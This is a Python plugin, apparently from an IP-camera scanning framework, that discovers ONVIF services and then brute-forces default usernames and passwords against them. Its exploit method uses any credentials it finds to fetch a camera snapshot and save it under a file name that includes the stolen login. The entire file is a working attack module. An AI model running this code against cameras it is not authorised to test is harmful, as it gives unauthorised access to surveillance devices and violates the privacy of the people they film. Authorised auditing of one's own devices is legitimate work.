"""ONVIF Service Discovery and Credential Testing"""
import requests
import xml.etree.ElementTree as ET

from loguru import logger

from .base import POCTemplate


class ONVIFDiscovery(POCTemplate):

    def __init__(self, config):
        super().__init__(config)
        self.name = self.get_file_name(__file__)
        self.product = 'ipcamera'
        self.product_version = ''
        self.ref = "https://www.onvif.org/"
        self.level = POCTemplate.level.medium
        self.desc = """
        ONVIF service discovery and credential testing.
        Many IP cameras support ONVIF protocol for interoperability.
        """

    def _onvif_request(self, ip, port, body, user=None, password=None, timeout=5):
        """Send ONVIF SOAP request"""
        headers = {
            'Content-Type': 'application/soap+xml; charset=utf-8',
        }

        # Add WS-Security header inside the SOAP envelope if credentials provided
        if user and password:
            import base64
            import hashlib
            import time
            import uuid

            nonce = base64.b64encode(uuid.uuid4().bytes).decode()
            timestamp = time.strftime('%Y-%m-%dT%H:%M:%SZ')
            password_digest = base64.b64encode(
                hashlib.sha1(
                    base64.b64decode(nonce) +
                    timestamp.encode() +
                    password.encode()
                ).digest()
            ).decode()

            security_header = f'''
            <s:Header>
                <Security xmlns="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
                    <UsernameToken>
                        <Username>{user}</Username>
                        <Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordDigest">{password_digest}</Password>
                        <Nonce EncodingType="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-soap-message-security-1.0#Base64Binary">{nonce}</Nonce>
                        <Created>{timestamp}</Created>
                    </UsernameToken>
                </Security>
            </s:Header>'''
            # Inject the security header into the SOAP envelope
            body = body.replace('<s:Body', f'{security_header}\n            <s:Body')

        try:
            r = self.session.post(
                url=f"http://{ip}:{port}/onvif/device_service",
                data=body,
                headers=headers,
                timeout=timeout,
                verify=False
            )
            return r
        except Exception as e:
            logger.debug(f"ONVIF error: {e}")
            return None

    def verify(self, ip, port=80):
        # Get device capabilities
        get_capabilities = '''<?xml version="1.0" encoding="UTF-8"?>
        <s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">
            <s:Body xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
                <GetCapabilities xmlns="http://www.onvif.org/ver10/device/wsdl">
                    <Category>All</Category>
                </GetCapabilities>
            </s:Body>
        </s:Envelope>'''

        r = self._onvif_request(ip, port, get_capabilities)
        if r and r.status_code == 200 and 'Capabilities' in r.text:
            # Try default credentials
            for user in self.config.users:
                for password in self.config.passwords:
                    try:
                        # Get device info with credentials
                        get_device_info = '''<?xml version="1.0" encoding="UTF-8"?>
                        <s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">
                            <s:Body xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
                                <GetDeviceInformation xmlns="http://www.onvif.org/ver10/device/wsdl"/>
                            </s:Body>
                        </s:Envelope>'''

                        r2 = self._onvif_request(ip, port, get_device_info, user, password)
                        if r2 and r2.status_code == 200 and 'Manufacturer' in r2.text:
                            # Parse manufacturer
                            try:
                                root = ET.fromstring(r2.text)
                                ns = {'tds': 'http://www.onvif.org/ver10/device/wsdl'}
                                manufacturer = root.find('.//tds:Manufacturer', ns)
                                model = root.find('.//tds:Model', ns)
                                product_name = f"onvif-{manufacturer.text if manufacturer is not None else 'unknown'}"
                                return ip, str(port), self.product, str(user), str(password), f"{self.name}-{product_name}"
                            except:
                                return ip, str(port), self.product, str(user), str(password), self.name
                    except Exception as e:
                        logger.error(e)

        return None

    def exploit(self, results):
        ip, port, product, user, password, vul = results
        # Try to get snapshot via ONVIF
        try:
            get_snapshot_uri = '''<?xml version="1.0" encoding="UTF-8"?>
            <s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">
                <s:Body xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
                    <GetSnapshotUri xmlns="http://www.onvif.org/ver20/media/wsdl">
                        <ProfileToken>Profile_1</ProfileToken>
                    </GetSnapshotUri>
                </s:Body>
            </s:Envelope>'''

            r = self._onvif_request(ip, port, get_snapshot_uri, user, password)
            if r and r.status_code == 200 and 'Uri' in r.text:
                # Extract snapshot URL
                import re
                match = re.search(r'<Uri>(.*?)</Uri>', r.text)
                if match:
                    snapshot_url = match.group(1)
                    img_file_name = f"{ip}-{port}-onvif-{user}-{password}.jpg"
                    return self._snapshot(snapshot_url, img_file_name)
        except Exception as e:
            logger.error(e)
        return 0


POCTemplate.register_poc(ONVIFDiscovery)
